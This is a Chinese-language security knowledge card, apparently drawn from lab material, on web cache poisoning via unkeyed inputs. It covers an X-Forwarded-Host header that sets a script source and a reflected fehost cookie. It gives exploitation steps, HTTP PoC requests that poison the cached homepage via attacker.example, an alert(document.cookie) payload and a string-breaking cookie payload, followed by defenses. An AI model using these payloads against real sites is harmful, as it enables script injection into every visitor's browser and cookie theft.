---
id: web-generic-cache-poisoning-unkeyed-header-cookie-xss
title: 未键标头/未键 Cookie 缓存投毒：X-Forwarded-Host 决定 tracking.js 引用地址、fehost Cookie 反射进页面 JS，投毒主页缓存执行 XSS
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: web-cache-poisoning-unkeyed-header-and-cookie-to-xss
aliases:
- 未键标头缓存投毒
- 未键 Cookie 缓存投毒
- X-Forwarded-Host 缓存投毒
- fehost Cookie 投毒
- Param Miner Guess headers
tags:
- web
- cache-poisoning
- unkeyed-input
- x-forwarded-host
- cookie
- reflected-xss
- param-miner
- cdn
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V818
  verified_at: '2026-11-15T14:19:33+08:00'
  notes: 已对照原文 2.1/2.2 与59张图片核对：Param Miner Guess headers 发现 X-Forwarded-Host 反射进 //test.com/resources/js/tracking.js、X-Cache miss→hit、exploit server 返回 alert(document.cookie)；未键 Cookie fehost=like 反射为 "frontend":"like"，payload someString"%2Balert(1)%2B"someString 得 "frontend":"someString"+alert(1)+"someString"；必须投毒根页面亦与原文一致。卡内合并两个同族未键输入变体，dedup 均 related/new，dup-scan 无 pair。
---

## 一句话结论

当反向代理/CDN 按固定缓存键（通常不含 `X-Forwarded-Host` 等自定义头，也不含 Cookie）判断请求等效时，这些「非缓存键」的值仍会被源站用于生成响应；若响应把 `X-Forwarded-Host` 拼进 `<script src>`、或把某个 Cookie 值反射进页面内联 JS，攻击者只要带着恶意非缓存键请求受害者会访问的同一个 URL，让恶意响应进入缓存，之后所有访问该 URL 的用户都会执行攻击者脚本。

## 原理

- **缓存键与等效请求**：缓存层（CDN/反代）用预设的请求头/路径等作为缓存键（cache key），键值相同的请求视为等效并直接返回缓存响应；其余头（`X-Forwarded-Host`、`X-Forwarded-Scheme`、Cookie 等）不参与键。投毒的必要条件：①存在非缓存键；②响应内容依赖该非缓存键的值。
- **未键标头**：应用信任 `X-Forwarded-Host` 并用于生成页面中的 `<script src="//<XFH>/resources/js/tracking.js">`。把 XFH 改成攻击者域名后，主页响应会去加载攻击者服务器上的 tracking.js；缓存保存该响应后，所有访问主页的用户都加载攻击者 JS。
- **未键 Cookie**：缓存键不含 Cookie，但页面内联 JS 把 `fehost` cookie 的值拼进字符串（如 `"frontend":"<fehost>"`）。把 cookie 值构造成 `someString"%2Balert(1)%2B"someString`（URL 编码的 `"+alert(1)+"`），闭合原字符串并拼接 JS 表达式，即可在页面脚本执行处注入。
- **为什么必须投毒根页面**：缓存以完整 URL 为粒度；受害者定期访问的是站点主页 `/`，只投毒商品页/二级路径不会命中受害者的请求。测试时给 URL 加随机参数（如 `?id=2`）避免自己的探测请求被缓存，同时观察 `X-Cache: miss`（未命中）与再次请求的 `X-Cache: hit`（命中）确认缓存生效与 TTL。
- **发现方法**：Burp 插件 Param Miner → `Guess headers`（默认设置）逐个头部值试探并比对响应差异，可直接报出被响应的头部；Cookie 参数可用浏览器开发者工具/请求比对定位被反射的 cookie 字段。

## 触发条件

- 目标前面存在缓存层且返回 `X-Cache`/`Age`/`Cache-Control: max-age` 等缓存标识。
- 站点存在参与响应生成但不参与缓存键的输入（自定义请求头、过期/辅助 Cookie、查询串等）。
- 受害者会周期性访问可被投毒的缓存 URL（实战中即主页等公共页面）。
- 响应可被缓存且 TTL 足够覆盖受害者访问窗口。

## 利用步骤

1. 用 Param Miner（Guess headers / Guess cookie parameters）或手工对比，找出影响响应体的非缓存键。
2. 构造带随机查询参数的探测请求，确认响应中出现了被反射的值，并检查 `X-Cache` 状态从 miss 到 hit。
3. 构造恶意值：
   - 标头：`X-Forwarded-Host: <攻击者服务器>`，并在攻击者服务器上准备 `/resources/js/tracking.js` 返回 `alert(document.cookie)`；
   - Cookie：`fehost=someString"%2Balert(1)%2B"someString`（闭合字符串注入）。
4. 对受害者会访问的根页面发起携带恶意非缓存键的请求（不加随机参数，确保写入目标 URL 的缓存），等待响应被缓存（`X-Cache: miss` 后再次请求为 `hit`）。
5. 等待/诱导受害者访问该 URL，缓存返回被投毒的响应，脚本在受害者浏览器执行。

## PoC

```http
# 1) 确认 X-Forwarded-Host 被用于生成 script src
GET /?cb=123 HTTP/1.1
Host: target.com
X-Forwarded-Host: test.com

# 响应体出现：<script src="//test.com/resources/js/tracking.js">

# 2) 投毒主页缓存（不带随机参数）
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.example

# 3) 攻击者服务器提供 https://attacker.example/resources/js/tracking.js
alert(document.cookie)
```

```http
# 未键 Cookie 变体：fehost 被反射进页面内联 JS 的 "frontend" 字段
GET / HTTP/1.1
Host: target.com
Cookie: session=...; fehost=someString"%2Balert(1)%2B"someString

# 响应中： "frontend":"someString"+alert(1)+"someString"
```

## 变体与关联

- 同一非缓存键思路的其他载体：X-Forwarded-Scheme 参与协议判断、未键查询串/未键查询参数、参数隐藏（分隔符解析不一致），见 [[web-generic-cache-poisoning-unkeyed-query-parameter-cloaking]]；多标头组合触发重定向的版本见 [[web-generic-cache-poisoning-multi-header-scheme-host-redirect-js]]。
- Host 头本身作为非缓存键时，可用重复 Host 让缓存与源站解析不同，见 [[web-generic-cache-poisoning-host-header-ambiguous-request]]。
- 真实世界相关：Chromium `cn_` 缓存键绕过见 [[web-generic-cache-poisoning-chromium-cn-cache-key-xss]]。

## 检测与防御

- 缓存层：把实际参与响应生成的所有输入（含 `X-Forwarded-Host`、`X-Forwarded-Scheme`、Cookie 中会被反射的字段）加入缓存键，或对响应设置 `Vary`；对含未知头/异常 Cookie 的请求不缓存。
- 应用层：不信任客户端提供的 Host/XFH 等头生成链接与脚本地址；对反射进 HTML/JS 的值做编码与白名单校验；设置 CSP 限制脚本来源。
- 检测：同一 URL 的缓存响应中出现非预期域名引用或注入脚本；短时间内在无参数根路径上出现带自定义头/Cookie 的探测请求并伴随 `X-Cache: miss→hit`。
